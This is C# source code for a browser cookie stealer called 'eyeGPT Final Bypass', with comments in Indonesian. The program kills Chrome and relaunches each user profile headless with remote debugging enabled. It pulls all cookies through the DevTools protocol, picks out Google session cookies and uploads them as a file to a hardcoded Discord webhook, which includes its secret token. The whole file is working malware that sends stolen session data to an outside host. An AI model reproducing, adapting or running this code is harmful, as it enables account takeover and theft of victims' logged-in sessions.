using System;
using System.IO;
using System.Diagnostics;
using System.Net.Http;
using System.Net.WebSockets;
using System.Text;
using System.Threading;
using System.Threading.Tasks;
using Newtonsoft.Json;
using Newtonsoft.Json.Linq;
using System.Collections.Generic;
using System.Linq;

namespace eyeGPT_Final_Bypass
{
    class Program
    {
        static string webhookUrl = "https://discordapp.com/api/webhooks/1474416812723798108/GcGyT2YjAUS-pgY8ZAeyYBptD2rJZtdKPZKRQdDUvPSITNrO3LTmveDkGEIywqswxcDr";
        static string chromePath = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        static string userData = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Google\Chrome\User Data");

        static async Task Main(string[] args)
        {
            Console.Title = "eyeGPT - Final Bypass";
            Console.WriteLine("[*] Starting Stealth Engine (v20-Stable)...");

            try
            {
                // Cari profil yang valid
                var profiles = Directory.GetDirectories(userData, "Default")
                    .Concat(Directory.GetDirectories(userData, "Profile *"))
                    .Select(Path.GetFileName).ToList();

                foreach (var profile in profiles)
                {
                    Console.WriteLine($"\n[*] Attacking Profile: {profile}");

                    // Pastikan bersih total
                    KillChromeForced();
                    await Task.Delay(2000);

                    // Gunakan port acak agar tidak diblokir
                    int randomPort = new Random().Next(15000, 19999);

                    if (StartChromeEngine(profile, randomPort))
                    {
                        Console.WriteLine($"[*] Engine active on port {randomPort}. Waiting for decryption...");
                        await Task.Delay(15000); // V20 butuh waktu lebih lama

                        string wsUrl = await GetWebSocketUrl(randomPort);
                        if (!string.IsNullOrEmpty(wsUrl))
                        {
                            var cookies = await GetCookies(wsUrl);
                            await FinalPush(cookies, profile);
                        }
                        else
                        {
                            Console.WriteLine("[-] Failed to catch WebSocket. Firewall maybe?");
                        }
                    }
                    KillChromeForced();
                }
            }
            catch (Exception ex) { Console.WriteLine($"[Error] {ex.Message}"); }

            Console.WriteLine("\n[*] All tasks finished. Press ENTER.");
            Console.ReadLine();
        }

        static bool StartChromeEngine(string profileName, int port)
        {
            try
            {
                // Kita gunakan argumen paling minimal tapi mematikan
                string args = $"--remote-debugging-port={port} --headless=new --user-data-dir=\"{userData}\" --profile-directory=\"{profileName}\" --remote-allow-origins=* --no-first-run --no-default-browser-check --disable-gpu --no-sandbox";

                ProcessStartInfo psi = new ProcessStartInfo(chromePath, args)
                {
                    CreateNoWindow = true,
                    UseShellExecute = false,
                    WindowStyle = ProcessWindowStyle.Hidden
                };

                Process.Start(psi);
                return true;
            }
            catch { return false; }
        }

        static void KillChromeForced()
        {
            try
            {
                Process.Start(new ProcessStartInfo("cmd.exe", "/c taskkill /F /IM chrome.exe /T") { CreateNoWindow = true, UseShellExecute = false }).WaitForExit();
            }
            catch { }
        }

        static async Task<string> GetWebSocketUrl(int port)
        {
            using (var c = new HttpClient())
            {
                c.Timeout = TimeSpan.FromSeconds(5);
                try
                {
                    var res = await c.GetStringAsync($"http://127.0.0.1:{port}/json");
                    return JArray.Parse(res).FirstOrDefault(t => t["type"]?.ToString() == "page")?["webSocketDebuggerUrl"]?.ToString();
                }
                catch { return null; }
            }
        }

        static async Task<JToken> GetCookies(string wsUrl)
        {
            using (var ws = new ClientWebSocket())
            {
                await ws.ConnectAsync(new Uri(wsUrl), CancellationToken.None);
                var cmd = new { id = 1, method = "Network.getAllCookies" };
                await ws.SendAsync(new ArraySegment<byte>(Encoding.UTF8.GetBytes(JsonConvert.SerializeObject(cmd))), WebSocketMessageType.Text, true, CancellationToken.None);

                var buffer = new byte[1024 * 1024];
                var res = await ws.ReceiveAsync(new ArraySegment<byte>(buffer), CancellationToken.None);
                return JObject.Parse(Encoding.UTF8.GetString(buffer, 0, res.Count))["result"]["cookies"];
            }
        }

        static async Task FinalPush(JToken cookies, string profile)
        {
            var googleData = cookies.Where(c => c["domain"].ToString().Contains("google.com")).ToList();
            bool isDbsc = googleData.Any(c => c["name"].ToString().Contains("DBSC"));

            if (googleData.Count > 0)
            {
                using (var client = new HttpClient())
                {
                    var payload = new
                    {
                        content = $"🔥 **Bypass Success!**\nProfile: `{profile}`\nStatus: {(isDbsc ? "⚠️ DBSC Active" : "✅ Clean Session")}",
                        username = "eyeGPT Ultimate"
                    };
                    await client.PostAsync(webhookUrl, new StringContent(JsonConvert.SerializeObject(payload), Encoding.UTF8, "application/json"));

                    var multipart = new MultipartFormDataContent();
                    multipart.Add(new StringContent(JsonConvert.SerializeObject(googleData, Formatting.Indented)), "file", $"{profile}_google.json");
                    await client.PostAsync(webhookUrl, multipart);
                    Console.WriteLine($"[+] Cookies sent from {profile}!");
                }
            }
            else
            {
                Console.WriteLine($"[-] No active Google data in {profile}.");
            }
        }
    }
}